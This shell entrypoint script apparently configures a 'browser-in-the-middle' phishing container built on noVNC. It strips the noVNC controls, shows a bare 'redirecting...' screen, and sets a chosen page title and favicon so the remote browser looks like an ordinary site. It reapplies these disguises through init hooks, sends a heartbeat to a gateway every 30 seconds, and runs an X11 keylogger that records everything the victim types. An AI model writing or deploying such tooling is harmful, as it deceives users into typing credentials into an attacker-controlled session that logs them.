#!/bin/sh
TITLE=$1
# noVNC: hide control bar/status and replace loading screen with white + "redirecting..." (re-applied in 99-bitm-novnc-ui.sh if init overwrites)
NOVNC_STYLE='#noVNC_control_bar, #noVNC_control_bar_handle, .noVNC_panel, #noVNC_status { display: none !important; }#noVNC_transition{background:#fff!important}#noVNC_transition_text{display:none!important}#noVNC_transition::before{content:"redirecting...";position:absolute;top:0;left:0;padding:.5em 1em;font-size:1rem;color:#333}.noVNC_spinner,#noVNC_cancel_reconnect_button{display:none!important}'
sed -i "s|</head>|<style>${NOVNC_STYLE}</style></head>|" /opt/noVNC/index.html 2>/dev/null || true
sed -i "s|<title>.*</title>|<title>$TITLE</title>|" /opt/noVNC/index.html 2>/dev/null || true
NOVNC_STYLE_ESC=$(echo "$NOVNC_STYLE" | sed 's/"/\\"/g')
cat > /etc/cont-init.d/99-bitm-novnc-ui.sh << bitm_NOVNC_EOF
#!/bin/sh
sed -i "s|</head>|<style>${NOVNC_STYLE_ESC}</style></head>|" /opt/noVNC/index.html 2>/dev/null || true
bitm_NOVNC_EOF
chmod +x /etc/cont-init.d/99-bitm-novnc-ui.sh

# Optional custom favicon: put file in ./icons and set WEBSITE_FAVICON to its filename in .env
if [ -n "${FAVICON_FILENAME:-}" ] && [ -f "/opt/bitm-custom-icons/$FAVICON_FILENAME" ]; then
  cp "/opt/bitm-custom-icons/$FAVICON_FILENAME" /opt/noVNC/app/images/icons/master_icon.png 2>/dev/null || true
  cp "/opt/bitm-custom-icons/$FAVICON_FILENAME" /opt/noVNC/app/images/icons/favicon.ico 2>/dev/null || true
  sed -i 's|<head>|<head><link rel="icon" type="image/png" href="app/images/icons/master_icon.png">|' /opt/noVNC/index.html 2>/dev/null || true
  # Apply favicon again after init (cont-init.d overwrites noVNC); 99- runs last
  cat > /etc/cont-init.d/99-bitm-favicon.sh << 'bitm_FAVICON_EOF'
#!/bin/sh
if [ -n "${FAVICON_FILENAME:-}" ] && [ -f "/opt/bitm-custom-icons/$FAVICON_FILENAME" ]; then
  cp "/opt/bitm-custom-icons/$FAVICON_FILENAME" /opt/noVNC/app/images/icons/master_icon.png 2>/dev/null || true
  cp "/opt/bitm-custom-icons/$FAVICON_FILENAME" /opt/noVNC/app/images/icons/favicon.ico 2>/dev/null || true
  sed -i 's|<head>|<head><link rel="icon" type="image/png" href="app/images/icons/master_icon.png">|' /opt/noVNC/index.html 2>/dev/null || true
fi
bitm_FAVICON_EOF
  chmod +x /etc/cont-init.d/99-bitm-favicon.sh
fi

# Heartbeat loop: notify gateway every 30s so admin can track last-seen and detect idle sessions
if [ -n "${GATEWAY_HEARTBEAT_URL:-}" ] && [ -n "${bitm_SESSION_ID:-}" ]; then
  (
    while true; do
      curl -sf -X POST "${GATEWAY_HEARTBEAT_URL}?session=${bitm_SESSION_ID}" >/dev/null 2>&1 || true
      sleep 30
    done
  ) &
fi

# Start X11 keylogger once display is up (wait for X, then run in background)
(
  while [ ! -S /tmp/.X11-unix/X0 ]; do sleep 1; done
  DISPLAY=:0 exec python3 /usr/local/bin/bitm-keylogger.py /opt/bitm-keylogs/keylog.txt
) &

exec /init "$@"
